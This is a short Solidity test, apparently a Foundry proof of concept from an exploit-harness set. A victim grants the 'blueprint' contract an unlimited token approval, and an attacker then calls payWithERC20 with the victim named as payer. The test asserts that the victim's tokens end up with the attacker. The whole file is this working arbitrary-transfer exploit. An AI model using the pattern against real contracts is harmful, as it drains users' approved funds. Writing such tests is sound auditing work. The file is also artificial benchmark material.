// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not gain");
    }
}
